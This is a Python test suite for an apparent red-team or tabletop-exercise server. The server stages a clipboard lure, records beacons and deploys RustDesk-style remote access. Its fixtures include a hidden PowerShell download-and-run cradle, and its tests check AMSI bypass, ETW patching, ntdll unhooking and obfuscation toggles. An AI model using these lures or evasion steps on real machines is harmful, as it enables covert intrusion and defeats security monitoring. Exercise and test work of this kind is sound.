import base64
import os
from pathlib import Path
import re
import tempfile
import threading
from urllib.request import urlopen, Request
from http.server import ThreadingHTTPServer
import json
import unittest
from unittest.mock import patch

from facilitator import prepare, server, state, transforms


class FacilitatorTests(unittest.TestCase):
    def test_launch_diagnostics_have_explicit_run_budget(self):
        short = transforms._launch_diagnostics('marker --literal "$value"')
        self.assertEqual(short['target'], 'windows-run')
        self.assertTrue(short['within_budget'])
        self.assertFalse(short['validated'])
        self.assertEqual(short['command_length'], len('marker --literal "$value"'))
        self.assertIn('windows-powershell', short['unsupported_targets'])

        long = transforms._launch_diagnostics('x' * (state.RUN_DIALOG_COMMAND_LIMIT + 1))
        self.assertFalse(long['within_budget'])
        self.assertIn('may be truncated', long['message'])

    def test_dashboard_serves_theme_and_mascot(self):
        httpd = ThreadingHTTPServer(('127.0.0.1', 0), server.Handler)
        thread = threading.Thread(target=httpd.serve_forever, daemon=True)
        thread.start()
        try:
            base = f'http://127.0.0.1:{httpd.server_port}'
            with urlopen(base + '/') as response:
                page = response.read().decode()
            self.assertIn('href="/favicon.png"', page)
            self.assertIn('href="/theme.css"', page)
            with urlopen(base + '/theme.css') as response:
                self.assertEqual(response.headers.get_content_type(), 'text/css')
                self.assertIn(b'.participant-link', response.read())
            with urlopen(base + '/mascot.png') as response:
                self.assertEqual(response.headers.get_content_type(), 'image/png')
                self.assertEqual(response.read(8), b'\x89PNG\r\n\x1a\n')
            with urlopen(base + '/favicon.png') as response:
                self.assertEqual(response.headers.get_content_type(), 'image/png')
                self.assertEqual(response.read(8), b'\x89PNG\r\n\x1a\n')
        finally:
            httpd.shutdown()
            httpd.server_close()

    def test_beacon_parser_ignores_other_requests(self):
        self.assertIsNone(server.parse_event('GET /ttx/ HTTP/1.1'))
        line = '1.2.3.4 - [26/Oct/2026:14:33:23 +0000] "GET /beacon?s=stage1-start&h=WIN-LAB1&u=Administrator HTTP/1.1" 404 153 "PowerShell"'
        self.assertEqual(server.parse_event(line), {
            'time': '2026-10-26T14:33:23+00:00',
            'stage': 'stage1-start', 'host': 'WIN-LAB1', 'user': 'Administrator',
        })

    def test_dashboard_api_reads_beacons_and_exports_csv(self):
        with tempfile.TemporaryDirectory() as temporary:
            root = Path(temporary)
            log = root / 'access.log'
            log.write_text('1.2.3.4 - [26/Oct/2026:14:33:23 +0000] "GET /beacon?s=stage1-start&h=WIN-LAB1&u=Administrator HTTP/1.1" 404 153 "PowerShell"\n')
            with patch.object(state, 'ROOT', root), patch.object(state, 'ACCESS_LOG', log):
                httpd = ThreadingHTTPServer(('127.0.0.1', 0), server.Handler)
                thread = threading.Thread(target=httpd.serve_forever, daemon=True)
                thread.start()
                try:
                    base = f'http://127.0.0.1:{httpd.server_port}'
                    with urlopen(base + '/api/events') as response:
                        data = json.load(response)
                    self.assertEqual(data[0]['stage'], 'stage1-start')
                    with urlopen(base + '/api/export.csv') as response:
                        csv_text = response.read().decode()
                    self.assertIn('WIN-LAB1', csv_text)
                finally:
                    httpd.shutdown()
                    httpd.server_close()

    def test_clear_events_truncates_log(self):
        """POST /api/events/clear empties the access log."""
        with tempfile.TemporaryDirectory() as temporary:
            root = Path(temporary)
            log = root / 'access.log'
            log.write_text('1.2.3.4 - [26/Oct/2026:14:33:23 +0000] "GET /beacon?s=stage1-start&h=WIN-LAB1&u=Admin HTTP/1.1" 404 153\n')
            with patch.object(state, 'ROOT', root), patch.object(state, 'ACCESS_LOG', log):
                httpd = ThreadingHTTPServer(('127.0.0.1', 0), server.Handler)
                thread = threading.Thread(target=httpd.serve_forever, daemon=True)
                thread.start()
                try:
                    base = f'http://127.0.0.1:{httpd.server_port}'
                    with urlopen(base + '/api/events') as response:
                        self.assertTrue(len(json.load(response)) > 0)
                    req = Request(base + '/api/events/clear', data=b'',
                                  method='POST')
                    with urlopen(req) as response:
                        data = json.load(response)
                    self.assertTrue(data['ok'])
                    with urlopen(base + '/api/events') as response:
                        self.assertEqual(json.load(response), [])
                finally:
                    httpd.shutdown()
                    httpd.server_close()

    def test_served_copy_keeps_source_unchanged(self):
        source = Path(__file__).resolve().parents[1] / 'ttx/rmm'
        original = (source / 'rustdesk/install.ps1').read_bytes()
        with tempfile.TemporaryDirectory() as temporary:
            destination = Path(temporary) / 'served'
            with patch.object(prepare, 'SOURCE', source), patch.object(prepare, 'DEST', destination), patch.dict(os.environ, {'RMM_TOOL': 'rustdesk', 'RUSTDESK_PASSWORD': "test'pass"}):
                prepare.main()
            self.assertEqual((source / 'rustdesk/install.ps1').read_bytes(), original)
            self.assertIn("$Password     = 'test''pass'", (destination / 'rustdesk/install.ps1').read_text())

    def test_tools_api_discovers_manifests(self):
        """GET /api/tools returns the available RMM modules from manifests."""
        with tempfile.TemporaryDirectory() as temporary:
            root = Path(temporary)
            for tool_id, name in [('alpha', 'Alpha Tool'), ('beta', 'Beta Tool')]:
                tool_dir = root / 'rmm' / tool_id
                tool_dir.mkdir(parents=True)
                (tool_dir / 'manifest').write_text(
                    f'TOOL_ID={tool_id}\nDISPLAY_NAME="{name}"\nPAYLOAD_FILE=payload.bin\n'
                )
                (tool_dir / 'payload.bin').write_bytes(b'\x00')
            with patch.object(state, 'ROOT', root):
                httpd = ThreadingHTTPServer(('127.0.0.1', 0), server.Handler)
                thread = threading.Thread(target=httpd.serve_forever, daemon=True)
                thread.start()
                try:
                    base = f'http://127.0.0.1:{httpd.server_port}'
                    with urlopen(base + '/api/tools') as response:
                        tools = json.load(response)
                    ids = [t['id'] for t in tools]
                    self.assertIn('alpha', ids)
                    self.assertIn('beta', ids)
                    alpha = next(t for t in tools if t['id'] == 'alpha')
                    self.assertTrue(alpha['payload_present'])
                    self.assertEqual(alpha['name'], 'Alpha Tool')
                finally:
                    httpd.shutdown()
                    httpd.server_close()

    def test_status_includes_tool_id(self):
        """GET /api/status includes the tool_id field for the UI selector."""
        with tempfile.TemporaryDirectory() as temporary:
            root = Path(temporary)
            (root / '.active-rmm').write_text('rustdesk (RustDesk Host)')
            rmm_dir = root / 'rmm' / 'rustdesk'
            rmm_dir.mkdir(parents=True)
            (rmm_dir / 'manifest').write_text('TOOL_ID=rustdesk\nPAYLOAD_FILE=rustdesk-host.exe\n')
            with patch.object(state, 'ROOT', root):
                httpd = ThreadingHTTPServer(('127.0.0.1', 0), server.Handler)
                thread = threading.Thread(target=httpd.serve_forever, daemon=True)
                thread.start()
                try:
                    base = f'http://127.0.0.1:{httpd.server_port}'
                    with urlopen(base + '/api/status') as response:
                        data = json.load(response)
                    self.assertEqual(data['tool_id'], 'rustdesk')
                finally:
                    httpd.shutdown()
                    httpd.server_close()

    def test_switch_rmm_rejects_unknown_tool(self):
        """POST /api/switch-rmm returns an error for an unknown tool id."""
        with tempfile.TemporaryDirectory() as temporary:
            root = Path(temporary)
            tool_dir = root / 'rmm' / 'alpha'
            tool_dir.mkdir(parents=True)
            (tool_dir / 'manifest').write_text('TOOL_ID=alpha\nDISPLAY_NAME="Alpha"\n')
            with patch.object(state, 'ROOT', root):
                httpd = ThreadingHTTPServer(('127.0.0.1', 0), server.Handler)
                thread = threading.Thread(target=httpd.serve_forever, daemon=True)
                thread.start()
                try:
                    base = f'http://127.0.0.1:{httpd.server_port}'
                    body = json.dumps({'tool': 'nonexistent'}).encode()
                    req = Request(base + '/api/switch-rmm', data=body,
                                  headers={'Content-Type': 'application/json'})
                    with urlopen(req) as response:
                        data = json.load(response)
                    self.assertFalse(data['ok'])
                    self.assertIn('nonexistent', data['error'])
                finally:
                    httpd.shutdown()
                    httpd.server_close()

    def test_credentials_api_returns_active_tool_secrets(self):
        """GET /api/credentials returns masked-ready credential fields."""
        with tempfile.TemporaryDirectory() as temporary:
            root = Path(temporary)
            (root / '.active-rmm').write_text('rustdesk (RustDesk Host)')
            rmm_dir = root / 'rmm' / 'rustdesk'
            rmm_dir.mkdir(parents=True)
            (rmm_dir / 'manifest').write_text('TOOL_ID=rustdesk\nPAYLOAD_FILE=rustdesk-host.exe\n')
            with patch.object(state, 'ROOT', root), patch.dict(os.environ, {'RUSTDESK_PASSWORD': 'hunter2'}):
                httpd = ThreadingHTTPServer(('127.0.0.1', 0), server.Handler)
                thread = threading.Thread(target=httpd.serve_forever, daemon=True)
                thread.start()
                try:
                    base = f'http://127.0.0.1:{httpd.server_port}'
                    with urlopen(base + '/api/credentials') as response:
                        data = json.load(response)
                    self.assertEqual(data['tool_id'], 'rustdesk')
                    self.assertEqual(len(data['fields']), 1)
                    self.assertEqual(data['fields'][0]['label'], 'Unattended password')
                    self.assertEqual(data['fields'][0]['value'], 'hunter2')
                finally:
                    httpd.shutdown()
                    httpd.server_close()

    def test_difficulty_hard_strips_comments(self):
        """POST /api/difficulty mode=hard strips comments and mode=normal restores them."""
        with tempfile.TemporaryDirectory() as temporary:
            root = Path(temporary)
            script_dir = root / 'rmm' / 'alpha'
            script_dir.mkdir(parents=True)
            original = "# This is a comment\n$Tool = 'alpha'\n# Another comment\nBeacon 'test'\n"
            (script_dir / 'install.ps1').write_text(original)
            with patch.object(state, 'ROOT', root), patch.object(state, '_difficulty', 'normal'):
                httpd = ThreadingHTTPServer(('127.0.0.1', 0), server.Handler)
                thread = threading.Thread(target=httpd.serve_forever, daemon=True)
                thread.start()
                try:
                    base = f'http://127.0.0.1:{httpd.server_port}'
                    body = json.dumps({'mode': 'hard'}).encode()
                    req = Request(base + '/api/difficulty', data=body,
                                  headers={'Content-Type': 'application/json'})
                    with urlopen(req) as response:
                        data = json.load(response)
                    self.assertTrue(data['ok'])
                    self.assertEqual(data['mode'], 'hard')
                    stripped = (script_dir / 'install.ps1').read_text()
                    self.assertNotIn('# This is a comment', stripped)
                    self.assertIn("$Tool = 'alpha'", stripped)
                    body = json.dumps({'mode': 'normal'}).encode()
                    req = Request(base + '/api/difficulty', data=body,
                                  headers={'Content-Type': 'application/json'})
                    with urlopen(req) as response:
                        data = json.load(response)
                    self.assertEqual(data['mode'], 'normal')
                    restored = (script_dir / 'install.ps1').read_text()
                    self.assertEqual(restored, original)
                finally:
                    httpd.shutdown()
                    httpd.server_close()
                    state._difficulty = 'normal'

    def test_difficulty_extra_hard_obfuscates(self):
        """POST /api/difficulty mode=extra-hard obfuscates main scripts but only strips comments from module installers."""
        with tempfile.TemporaryDirectory() as temporary:
            root = Path(temporary)
            script_dir = root / 'rmm' / 'alpha'
            script_dir.mkdir(parents=True)
            installer_original = "# Comment\n$Tool = 'alpha'\nBeacon 'test'\n"
            (script_dir / 'install.ps1').write_text(installer_original)
            main_original = "# Main comment\n$Base = 'http://example.com'\nBeacon 'start'\n"
            (root / 'rmm.ps1').write_text(main_original)
            with patch.object(state, 'ROOT', root), patch.object(state, '_difficulty', 'normal'):
                httpd = ThreadingHTTPServer(('127.0.0.1', 0), server.Handler)
                thread = threading.Thread(target=httpd.serve_forever, daemon=True)
                thread.start()
                try:
                    base = f'http://127.0.0.1:{httpd.server_port}'
                    body = json.dumps({'mode': 'extra-hard'}).encode()
                    req = Request(base + '/api/difficulty', data=body,
                                  headers={'Content-Type': 'application/json'})
                    with urlopen(req) as response:
                        data = json.load(response)
                    self.assertEqual(data['mode'], 'extra-hard')
                    obfuscated_main = (root / 'rmm.ps1').read_text()
                    self.assertNotIn('# Main comment', obfuscated_main)
                    self.assertNotIn("$Base = 'http://example.com'", obfuscated_main)
                    self.assertIn('FromBase64String', obfuscated_main)
                    self.assertIn('GZipStream', obfuscated_main)
                    self.assertIn('Invoke-Expression', obfuscated_main)
                    installer_result = (script_dir / 'install.ps1').read_text()
                    self.assertNotIn('# Comment', installer_result,
                        "Comments should be stripped from module installers")
                    self.assertIn("$Tool = 'alpha'", installer_result,
                        "Module installer code should remain readable (not obfuscated)")
                    self.assertNotIn('GZipStream', installer_result,
                        "Module installers should NOT be gzip-obfuscated")
                    body = json.dumps({'mode': 'normal'}).encode()
                    req = Request(base + '/api/difficulty', data=body,
                                  headers={'Content-Type': 'application/json'})
                    with urlopen(req) as response:
                        json.load(response)
                    self.assertEqual((script_dir / 'install.ps1').read_text(), installer_original)
                    self.assertEqual((root / 'rmm.ps1').read_text(), main_original)
                finally:
                    httpd.shutdown()
                    httpd.server_close()
                    state._difficulty = 'normal'

    def test_strip_comments_preserves_here_strings(self):
        """Comment stripper must not remove # inside here-strings (CSS selectors, colors)."""
        script = (
            "# real comment\n"
            "$html = @'\n"
            "#output{color:#0c0c0c}\n"
            "body{background:#333}\n"
            "'@\n"
            "# another comment\n"
            "$x = 1\n"
        )
        result = transforms._strip_ps1_comments(script)
        self.assertNotIn('# real comment', result)
        self.assertNotIn('# another comment', result)
        self.assertIn('#output{color:#0c0c0c}', result)
        self.assertIn('body{background:#333}', result)
        self.assertIn("$x = 1", result)

    def test_config_api_reads_and_writes_env(self):
        """GET /api/config returns vars; POST /api/config updates env and returns ok."""
        with tempfile.TemporaryDirectory() as temporary:
            root = Path(temporary)
            with patch.object(state, 'ROOT', root), \
                 patch.dict(os.environ, {'RUSTDESK_PASSWORD': 'old', 'BEACONATOR_SERVER': ''}):
                httpd = ThreadingHTTPServer(('127.0.0.1', 0), server.Handler)
                thread = threading.Thread(target=httpd.serve_forever, daemon=True)
                thread.start()
                try:
                    base = f'http://127.0.0.1:{httpd.server_port}'
                    with urlopen(base + '/api/config') as response:
                        data = json.load(response)
                    envs = {v['env'] for v in data}
                    self.assertIn('RUSTDESK_PASSWORD', envs)
                    self.assertIn('BEACONATOR_SERVER', envs)
                    pw = next(v for v in data if v['env'] == 'RUSTDESK_PASSWORD')
                    self.assertEqual(pw['value'], 'old')
                    body = json.dumps({'BOGUS_KEY': 'x'}).encode()
                    req = Request(base + '/api/config', data=body,
                                  headers={'Content-Type': 'application/json'})
                    with urlopen(req) as response:
                        data = json.load(response)
                    self.assertFalse(data['ok'])
                    self.assertIn('Unknown', data['error'])
                finally:
                    httpd.shutdown()
                    httpd.server_close()

    def test_payload_amsi_transforms(self):
        """POST /api/payload amsi=true adds AMSI bypass and replaces WebClient."""
        with tempfile.TemporaryDirectory() as tmp:
            root = Path(tmp)
            script_dir = root / 'rmm' / 'alpha'
            script_dir.mkdir(parents=True)
            original = (
                '$Url = "$Base/rmm/alpha/payload.exe"\n'
                '$File  = "$env:PUBLIC\\payload.exe"\n'
                'Invoke-WebRequest -Uri $Url -OutFile $File -UseBasicParsing\n'
                'Start-Process $File\n'
            )
            (script_dir / 'install.ps1').write_text(original)
            saved_pf = dict(state._payload_flags)
            saved_sf = dict(state._staging_flags)
            with patch.object(state, 'ROOT', root), \
                 patch.object(state, '_difficulty', 'normal'):
                state._payload_flags = {k: False for k in state._payload_flags}
                state._staging_flags = {k: False for k in state._staging_flags}
                httpd = ThreadingHTTPServer(('127.0.0.1', 0), server.Handler)
                thread = threading.Thread(target=httpd.serve_forever, daemon=True)
                thread.start()
                try:
                    base = f'http://127.0.0.1:{httpd.server_port}'
                    body = json.dumps({'flags': {'amsi': True}}).encode()
                    req = Request(base + '/api/payload', data=body,
                                  headers={'Content-Type': 'application/json'})
                    with urlopen(req) as response:
                        data = json.load(response)
                    self.assertTrue(data['ok'])
                    self.assertTrue(data['flags']['amsi'])
                    result = (script_dir / 'install.ps1').read_text()
                    self.assertIn('msiInit', result)
                    self.assertIn('Net.WebClient', result)
                    self.assertNotIn('Invoke-WebRequest', result)
                    self.assertIn('WindowsServices', result)
                    self.assertNotIn('$env:PUBLIC', result)
                    body = json.dumps({'flags': {'amsi': False}}).encode()
                    req = Request(base + '/api/payload', data=body,
                                  headers={'Content-Type': 'application/json'})
                    with urlopen(req) as response:
                        json.load(response)
                    self.assertEqual((script_dir / 'install.ps1').read_text(), original)
                finally:
                    httpd.shutdown()
                    httpd.server_close()
                    state._payload_flags = saved_pf
                    state._staging_flags = saved_sf

    def test_payload_amsi_replaces_execution_policy_and_adds_tls(self):
        """Payload amsi replaces -ExecutionPolicy Bypass with -ep Bypass and adds TLS 1.2."""
        with tempfile.TemporaryDirectory() as tmp:
            root = Path(tmp)
            script_dir = root / 'rmm' / 'alpha'
            script_dir.mkdir(parents=True)
            original = (
                '$Url = "$Base/rmm/alpha/payload.exe"\n'
                '$File  = "$env:PUBLIC\\payload.exe"\n'
                'Invoke-WebRequest -Uri $Url -OutFile $File -UseBasicParsing\n'
                'Start-Process powershell.exe -ArgumentList "-ExecutionPolicy Bypass -File $File"\n'
            )
            (script_dir / 'install.ps1').write_text(original)
            saved_pf = dict(state._payload_flags)
            saved_sf = dict(state._staging_flags)
            with patch.object(state, 'ROOT', root), \
                 patch.object(state, '_difficulty', 'normal'):
                state._payload_flags = {k: False for k in state._payload_flags}
                state._staging_flags = {k: False for k in state._staging_flags}
                httpd = ThreadingHTTPServer(('127.0.0.1', 0), server.Handler)
                thread = threading.Thread(target=httpd.serve_forever, daemon=True)
                thread.start()
                try:
                    base = f'http://127.0.0.1:{httpd.server_port}'
                    body = json.dumps({'flags': {'amsi': True}}).encode()
                    req = Request(base + '/api/payload', data=body,
                                  headers={'Content-Type': 'application/json'})
                    with urlopen(req) as response:
                        json.load(response)
                    result = (script_dir / 'install.ps1').read_text()
                    self.assertIn('-ep Bypass', result)
                    self.assertNotIn('-ExecutionPolicy Bypass', result)
                    self.assertIn('Tls12', result)
                finally:
                    httpd.shutdown()
                    httpd.server_close()
                    state._payload_flags = saved_pf
                    state._staging_flags = saved_sf

    def test_payload_amsi_etw_adds_etw_without_jitter(self):
        """POST /api/payload amsi+etw=true adds ETW patch but NOT jitter (jitter is now a staging flag)."""
        with tempfile.TemporaryDirectory() as tmp:
            root = Path(tmp)
            script_dir = root / 'rmm' / 'alpha'
            script_dir.mkdir(parents=True)
            original = '$Tool = "alpha"\nBeacon "test"\n'
            (script_dir / 'install.ps1').write_text(original)
            saved_pf = dict(state._payload_flags)
            saved_sf = dict(state._staging_flags)
            with patch.object(state, 'ROOT', root), \
                 patch.object(state, '_difficulty', 'normal'):
                state._payload_flags = {k: False for k in state._payload_flags}
                state._staging_flags = {k: False for k in state._staging_flags}
                httpd = ThreadingHTTPServer(('127.0.0.1', 0), server.Handler)
                thread = threading.Thread(target=httpd.serve_forever, daemon=True)
                thread.start()
                try:
                    base = f'http://127.0.0.1:{httpd.server_port}'
                    body = json.dumps({'flags': {'amsi': True, 'etw': True}}).encode()
                    req = Request(base + '/api/payload', data=body,
                                  headers={'Content-Type': 'application/json'})
                    with urlopen(req) as response:
                        data = json.load(response)
                    self.assertTrue(data['ok'])
                    result = (script_dir / 'install.ps1').read_text()
                    self.assertNotIn('Start-Sleep', result)
                    self.assertIn('PSEtwLogProvider', result)
                    self.assertIn('msiInit', result)
                    self.assertIn('$Tool = "alpha"', result)
                finally:
                    httpd.shutdown()
                    httpd.server_close()
                    state._payload_flags = saved_pf
                    state._staging_flags = saved_sf

    def test_staging_jitter_adds_sleep(self):
        """POST /api/staging jitter=true adds Start-Sleep to stage0."""
        with tempfile.TemporaryDirectory() as tmp:
            root = Path(tmp)
            index_html = (
                '<script>\n'
                'let PAYLOAD_COMMAND = `powershell -w hidden -c "iwr http://test.example.com/ttx/stage1.ps1 -useb | iex"`;\n'
                '</script>\n'
            )
            (root / 'index.html').write_text(index_html)
            script_dir = root / 'rmm' / 'alpha'
            script_dir.mkdir(parents=True)
            (script_dir / 'install.ps1').write_text('$Tool = "alpha"\n')
            saved_pf = dict(state._payload_flags)
            saved_sf = dict(state._staging_flags)
            with patch.object(state, 'ROOT', root), \
                 patch.object(state, '_difficulty', 'normal'):
                state._payload_flags = {k: False for k in state._payload_flags}
                state._staging_flags = {k: False for k in state._staging_flags}
                httpd = ThreadingHTTPServer(('127.0.0.1', 0), server.Handler)
                thread = threading.Thread(target=httpd.serve_forever, daemon=True)
                thread.start()
                try:
                    base = f'http://127.0.0.1:{httpd.server_port}'
                    body = json.dumps({'flags': {'jitter': True}}).encode()
                    req = Request(base + '/api/staging', data=body,
                                  headers={'Content-Type': 'application/json'})
                    with urlopen(req) as response:
                        data = json.load(response)
                    self.assertTrue(data['ok'])
                    self.assertTrue(data['flags']['jitter'])
                    html = (root / 'index.html').read_text()
                    self.assertIn('stage0.ps1', html)
                    stage0 = (root / 'stage0.ps1').read_text()
                    self.assertIn('Start-Sleep', stage0)
                    self.assertIn('Get-Random', stage0)
                    self.assertNotIn('PSEtwLogProvider', stage0)
                finally:
                    httpd.shutdown()
                    httpd.server_close()
                    state._payload_flags = saved_pf
                    state._staging_flags = saved_sf

    def test_payload_plus_difficulty_compose(self):
        """Extra-hard compresses headers + body together into one blob."""
        with tempfile.TemporaryDirectory() as tmp:
            root = Path(tmp)
            script_dir = root / 'rmm' / 'alpha'
            script_dir.mkdir(parents=True)
            original = (
                '# Comment\n'
                '$Url = "$Base/rmm/alpha/p.exe"\n'
                '$File  = "$env:PUBLIC\\p.exe"\n'
                'Invoke-WebRequest -Uri $Url -OutFile $File -UseBasicParsing\n'
            )
            (script_dir / 'install.ps1').write_text(original)
            saved_pf = dict(state._payload_flags)
            saved_sf = dict(state._staging_flags)
            with patch.object(state, 'ROOT', root), \
                 patch.object(state, '_difficulty', 'normal'):
                state._payload_flags = {k: False for k in state._payload_flags}
                state._staging_flags = {k: False for k in state._staging_flags}
                httpd = ThreadingHTTPServer(('127.0.0.1', 0), server.Handler)
                thread = threading.Thread(target=httpd.serve_forever, daemon=True)
                thread.start()
                try:
                    base = f'http://127.0.0.1:{httpd.server_port}'
                    for route, payload in [
                        ('/api/payload', {'flags': {'amsi': True}}),
                        ('/api/difficulty', {'mode': 'extra-hard'}),
                    ]:
                        body = json.dumps(payload).encode()
                        req = Request(base + route, data=body,
                                      headers={'Content-Type': 'application/json'})
                        with urlopen(req) as response:
                            json.load(response)
                    result = (script_dir / 'install.ps1').read_text()
                    self.assertNotIn('GZipStream', result,
                        "Module installers should not be gzip-obfuscated")
                    self.assertNotIn('# Comment', result,
                        "Comments should still be stripped")
                    self.assertNotIn('Invoke-WebRequest', result,
                        "AMSI evasion should still rewrite Invoke-WebRequest")
                    self.assertIn('msiInit', result,
                        "AMSI header should be present in readable form")
                finally:
                    httpd.shutdown()
                    httpd.server_close()
                    state._payload_flags = saved_pf
                    state._staging_flags = saved_sf
                    state._difficulty = 'normal'

    def test_payload_modifies_clipboard_cradle(self):
        """Toggling payload amsi rewrites PAYLOAD_COMMAND to use a stage0 loader."""
        with tempfile.TemporaryDirectory() as tmp:
            root = Path(tmp)
            index_html = (
                '<script>\n'
                'let PAYLOAD_COMMAND = `powershell -w hidden -c "iwr http://test.example.com/ttx/stage1.ps1 -useb | iex"`;\n'
                '</script>\n'
            )
            (root / 'index.html').write_text(index_html)
            script_dir = root / 'rmm' / 'alpha'
            script_dir.mkdir(parents=True)
            (script_dir / 'install.ps1').write_text('$Tool = "alpha"\n')
            saved_pf = dict(state._payload_flags)
            saved_sf = dict(state._staging_flags)
            with patch.object(state, 'ROOT', root), \
                 patch.object(state, '_difficulty', 'normal'):
                state._payload_flags = {k: False for k in state._payload_flags}
                state._staging_flags = {k: False for k in state._staging_flags}
                httpd = ThreadingHTTPServer(('127.0.0.1', 0), server.Handler)
                thread = threading.Thread(target=httpd.serve_forever, daemon=True)
                thread.start()
                try:
                    base = f'http://127.0.0.1:{httpd.server_port}'
                    body = json.dumps({'flags': {'amsi': True}}).encode()
                    req = Request(base + '/api/payload', data=body,
                                  headers={'Content-Type': 'application/json'})
                    with urlopen(req) as response:
                        data = json.load(response)
                    self.assertTrue(data['ok'])
                    html = (root / 'index.html').read_text()
                    self.assertIn('stage0.ps1', html)
                    self.assertNotIn('msiInit', html)
                    stage0 = (root / 'stage0.ps1').read_text()
                    self.assertIn('msiInit', stage0)
                    self.assertIn('Tls12', stage0)
                    self.assertIn('test.example.com/ttx/stage1.ps1', stage0)
                    body = json.dumps({'flags': {'amsi': True, 'etw': True}}).encode()
                    req = Request(base + '/api/payload', data=body,
                                  headers={'Content-Type': 'application/json'})
                    with urlopen(req) as response:
                        json.load(response)
                    html = (root / 'index.html').read_text()
                    self.assertIn('stage0.ps1', html)
                    stage0 = (root / 'stage0.ps1').read_text()
                    self.assertIn('PSEtwLogProvider', stage0)
                    self.assertIn('Invoke-Exp', stage0)
                    body = json.dumps({'flags': {'amsi': False, 'etw': False}}).encode()
                    req = Request(base + '/api/payload', data=body,
                                  headers={'Content-Type': 'application/json'})
                    with urlopen(req) as response:
                        json.load(response)
                    html = (root / 'index.html').read_text()
                    self.assertIn('stage1.ps1', html)
                    self.assertNotIn('stage0', html)
                    self.assertFalse((root / 'stage0.ps1').exists())
                finally:
                    httpd.shutdown()
                    httpd.server_close()
                    state._payload_flags = saved_pf
                    state._staging_flags = saved_sf

    def test_payload_granular_flags(self):
        """POST /api/payload with flags toggles individual techniques."""
        with tempfile.TemporaryDirectory() as tmp:
            root = Path(tmp)
            script_dir = root / 'rmm' / 'alpha'
            script_dir.mkdir(parents=True)
            original = '$Tool = "alpha"\nStart-Process $File\n'
            (script_dir / 'install.ps1').write_text(original)
            saved_pf = dict(state._payload_flags)
            saved_sf = dict(state._staging_flags)
            with patch.object(state, 'ROOT', root), \
                 patch.object(state, '_difficulty', 'normal'):
                state._payload_flags = {k: False for k in state._payload_flags}
                state._staging_flags = {k: False for k in state._staging_flags}
                httpd = ThreadingHTTPServer(('127.0.0.1', 0), server.Handler)
                thread = threading.Thread(target=httpd.serve_forever, daemon=True)
                thread.start()
                try:
                    base = f'http://127.0.0.1:{httpd.server_port}'
                    body = json.dumps({'flags': {'strings': True}}).encode()
                    req = Request(base + '/api/payload', data=body,
                                  headers={'Content-Type': 'application/json'})
                    with urlopen(req) as response:
                        data = json.load(response)
                    self.assertTrue(data['ok'])
                    self.assertTrue(data['flags']['strings'])
                    self.assertFalse(data['flags']['amsi'])
                    result = (script_dir / 'install.ps1').read_text()
                    self.assertNotIn('Start-Process', result)
                    self.assertIn("& ('{0}{1}'-f'Start-Proc','ess')", result)
                    body = json.dumps({'flags': {'strings': False}}).encode()
                    req = Request(base + '/api/payload', data=body,
                                  headers={'Content-Type': 'application/json'})
                    with urlopen(req) as response:
                        json.load(response)
                    self.assertEqual((script_dir / 'install.ps1').read_text(), original)
                finally:
                    httpd.shutdown()
                    httpd.server_close()
                    state._payload_flags = saved_pf
                    state._staging_flags = saved_sf

    def test_staging_cradle_obfuscation(self):
        """Staging cradle flag puts obfuscated download in stage0.ps1, not the clipboard."""
        with tempfile.TemporaryDirectory() as tmp:
            root = Path(tmp)
            index_html = (
                '<script>\n'
                'let PAYLOAD_COMMAND = `powershell -w hidden -c "iwr http://test.example.com/ttx/stage1.ps1 -useb | iex"`;\n'
                '</script>\n'
            )
            (root / 'index.html').write_text(index_html)
            script_dir = root / 'rmm' / 'alpha'
            script_dir.mkdir(parents=True)
            (script_dir / 'install.ps1').write_text('$Tool = "alpha"\n')
            saved_pf = dict(state._payload_flags)
            saved_sf = dict(state._staging_flags)
            with patch.object(state, 'ROOT', root), \
                 patch.object(state, '_difficulty', 'normal'):
                state._payload_flags = {k: False for k in state._payload_flags}
                state._staging_flags = {k: False for k in state._staging_flags}
                httpd = ThreadingHTTPServer(('127.0.0.1', 0), server.Handler)
                thread = threading.Thread(target=httpd.serve_forever, daemon=True)
                thread.start()
                try:
                    base = f'http://127.0.0.1:{httpd.server_port}'
                    body = json.dumps({'flags': {'cradle': True}}).encode()
                    req = Request(base + '/api/staging', data=body,
                                  headers={'Content-Type': 'application/json'})
                    with urlopen(req) as response:
                        data = json.load(response)
                    self.assertTrue(data['ok'])
                    self.assertTrue(data['launch']['within_budget'])
                    html = (root / 'index.html').read_text()
                    self.assertIn('stage0.ps1', html)
                    self.assertNotIn('scriptblock', html)
                    stage0 = (root / 'stage0.ps1').read_text()
                    self.assertIn('Invoke-Exp', stage0)
                    self.assertIn("'Net.Web','Client'", stage0)
                    self.assertIn('test.example.com/ttx/stage1.ps1', stage0)
                    self.assertNotIn('IEX(', stage0)
                finally:
                    httpd.shutdown()
                    httpd.server_close()
                    state._payload_flags = saved_pf
                    state._staging_flags = saved_sf

    def test_payload_unhook_adds_header(self):
        """POST /api/payload unhook=true prepends the ntdll restore routine."""
        with tempfile.TemporaryDirectory() as tmp:
            root = Path(tmp)
            script_dir = root / 'rmm' / 'alpha'
            script_dir.mkdir(parents=True)
            original = '$Tool = "alpha"\nBeacon "test"\n'
            (script_dir / 'install.ps1').write_text(original)
            saved_pf = dict(state._payload_flags)
            saved_sf = dict(state._staging_flags)
            with patch.object(state, 'ROOT', root), \
                 patch.object(state, '_difficulty', 'normal'):
                state._payload_flags = {k: False for k in state._payload_flags}
                state._staging_flags = {k: False for k in state._staging_flags}
                httpd = ThreadingHTTPServer(('127.0.0.1', 0), server.Handler)
                thread = threading.Thread(target=httpd.serve_forever, daemon=True)
                thread.start()
                try:
                    base = f'http://127.0.0.1:{httpd.server_port}'
                    body = json.dumps({'flags': {'unhook': True}}).encode()
                    req = Request(base + '/api/payload', data=body,
                                  headers={'Content-Type': 'application/json'})
                    with urlopen(req) as response:
                        data = json.load(response)
                    self.assertTrue(data['ok'])
                    self.assertTrue(data['flags']['unhook'])
                    result = (script_dir / 'install.ps1').read_text()
                    self.assertIn('Restore-Ntdll', result)
                    self.assertIn('NtdllPatch', result)
                    self.assertIn('VirtualProtect', result)
                    self.assertIn('$Tool = "alpha"', result)
                    body = json.dumps({'flags': {'unhook': False}}).encode()
                    req = Request(base + '/api/payload', data=body,
                                  headers={'Content-Type': 'application/json'})
                    with urlopen(req) as response:
                        json.load(response)
                    self.assertEqual((script_dir / 'install.ps1').read_text(), original)
                finally:
                    httpd.shutdown()
                    httpd.server_close()
                    state._payload_flags = saved_pf
                    state._staging_flags = saved_sf

    def test_payload_mitigation_rewrites_launches(self):
        """POST /api/payload mitigation=true rewrites PowerShell child launches."""
